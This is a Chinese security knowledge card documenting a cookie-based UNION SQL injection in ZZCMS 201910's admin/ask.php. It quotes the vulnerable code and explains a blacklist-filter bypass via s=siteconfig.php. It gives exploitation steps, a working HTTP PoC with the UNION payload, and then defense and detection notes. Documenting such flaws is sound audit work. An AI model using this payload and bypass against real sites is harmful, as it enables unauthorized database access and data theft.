---
id: web-generic-sqli-zzcms-ask-cookie-union-option
title: ZZCMS 201910 admin/ask.php askbigclassid Cookie 注入：parentid= 裸拼接，UNION 结果回显到 option 标签
type: scenario
domain: web
path: web/generic/sqli
technique: cookie-value-sql-concat-union-option-echo
aliases:
- ZZCMS ask.php 注入
- askbigclassid 注入
- Cookie 传参 UNION
- parentid 拼接注入
tags:
- php
- sqli
- zzcms
- cookie
- union
- audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: ZZCMS 201910（原文标题与审计版本）
verification:
  verified_by: verifier-V858
  verified_at: '2026-11-16T11:18:46+08:00'
  notes: 已对照原文全文与11图核对：图02 Seay 定位 admin/ask.php parentid 无引号拼接、图05 if($_COOKIE[askbigclassid]!='') 后裸拼 SQL 且 option 回显 classid/classname、图07 do=add→add()、图04/11 UNION 11 列回显库名 zzcms、图08 直接被 stopsqlin 拦、图10 开关条件与图11 s=siteconfig.php 绕过成功均一致。修正：列名 classzssm→classzsm（图03）、回显 option 序号改为第3个（下标2，图11）。affected_versions=ZZCMS 201910（原文标题明确）。dedup 除自身外候选均 new。未验证点：PoC 未在本机复跑；原文未展示 admin 目录登录步骤，卡内已注明需视后台会话校验而定。
---

## 一句话结论

ZZCMS 201910 的 `admin/ask.php` 在 `add()` 中把 `$_COOKIE["askbigclassid"]` 原样拼进 `select * from zzcms_askclass where parentid=<值> order by xuhao asc`，攻击者用 `-1 union select database(),2,...,11` 即可读出库名等数据；查询结果会被 `fetch_array()` 逐行打印到页面的 `<option>` 标签，形成直接回显。

## 原理

- 漏洞代码：`$sql = "select * from zzcms_askclass where parentid=" . $_COOKIE["askbigclassid"] . " order by xuhao asc";`，Cookie 值未经任何转义直接进入 SQL 的数字上下文；由于拼接点之后没有引号包裹，整个后续片段都可控。
- 入口调用：`admin/ask.php` 顶部按 `$_GET["do"]` 分发，`do=add` 时调用 `add()`；`add()` 内先判断 Cookie 非空再执行上面这条 SQL。
- 回显：`query($sql)` 后用 `while ($row = fetch_array($rs))` 遍历，把 `$row["classid"]` 与 `$row["classname"]` 输出到 `<option value="...">...</option>`；`zzcms_askclass` 共 11 列（classid、parentid、classname、classzsm、img、skin、xuhao、isshow、title、keyword、description），因此 UNION 需要补齐 11 个字段。
- 前置过滤：CMS 自带 `inc/stopsqlin.php` 会对 GET/POST/COOKIE 做关键字黑名单（`select|update|and|or|delete|insert|truncate|char|into|iframe|script`），直接发 `select` 会被 `showmsg` 拦下；原文通过 URL 加 `s=siteconfig.php` 使过滤入口条件失效，从而整体跳过黑名单（见关联卡）。

## 触发条件

- 目标为 ZZCMS 201910（原文审计版本；其他版本需按同一文件核对）。
- 能访问 `admin/ask.php` 并触发 `do=add` 分支。原文 PoC 未展示登录步骤；若目标后台对 `admin/` 目录有会话校验，则需要先拿到后台会话（该注入本身不提供认证绕过）。
- 需要绕过 stopsqlin 全局关键字过滤，否则含 `select/union` 的 Cookie 会被拦截。

## 利用步骤

1. 白盒/黑盒确认 `zzcms_askclass` 的列数：原文用数据库客户端执行 `select * from zzcms_askclass where parentid=1` 确认 11 列。
2. 构造 Cookie：`askbigclassid=-1 union select database(),2,3,4,5,6,7,8,9,10,11`（`-1` 保证主查询为空，UNION 行直接进入结果集）。
3. 请求 `GET /zzcms/admin/ask.php?do=add&s=siteconfig.php`，`s` 参数用于跳过 stopsqlin 过滤。
4. 在响应第 3 个 `<option>`（下标 2）中读取库名；替换 `database()` 为 `user()`、`@@version` 或子查询即可继续取数。
5. 若字段位置被替换成字符串而非数字，注意保持 11 列对齐，否则报列数不一致。

## PoC

```http
GET /zzcms/admin/ask.php?do=add&s=siteconfig.php HTTP/1.1
Host: target
Cookie: askbigclassid=-1 union select database(),2,3,4,5,6,7,8,9,10,11
```

响应中的回显（示意）：

```html
<option value="zzcms">3</option>
```

自动化验证思路（原文脚本）：请求后取第 3 个 `<option>`（下标 2），用正则提取 `value`，当 Cookie 为 `-1 union select user(),2,...,11` 时匹配 `root@localhost` 即判定存在注入。

## 变体与关联

- 关联：过滤绕过手法见 [[web-php-strpos-eq-zero-false-compare-waf-gate-bypass]]（即 `s=siteconfig.php` 使 stopsqlin 入口条件为假）。
- 关联：同 CMS 的其它注入面与后续利用见 [[web-generic-sqli-zzcms-adv2-update-bitwise-or-time-blind]]、[[web-php-rce-empirebak-backup-tablename-config-injection]]。
- 变体：Cookie 可控点也可改用报错/时间盲注形态；回显位置可改为 `<option value>` 之外的 `classname` 文本。

## 检测与防御

- 防御：所有 SQL 使用预处理与参数绑定；`parentid` 强制 `intval()`；不要用 Cookie 传业务 ID。
- 检测：`admin/ask.php` 请求的 Cookie 出现 `union`、`select`、`information_schema` 等关键字；URL 出现与业务无关的 `s=siteconfig.php` 之类白名单词注入痕迹；数据库慢查询/错误日志中的 UNION 语句。
- 加固：后台目录限制来源 IP；stopsqlin 过滤条件改为严格比较（`!== false`）并对所有参数无条件执行。
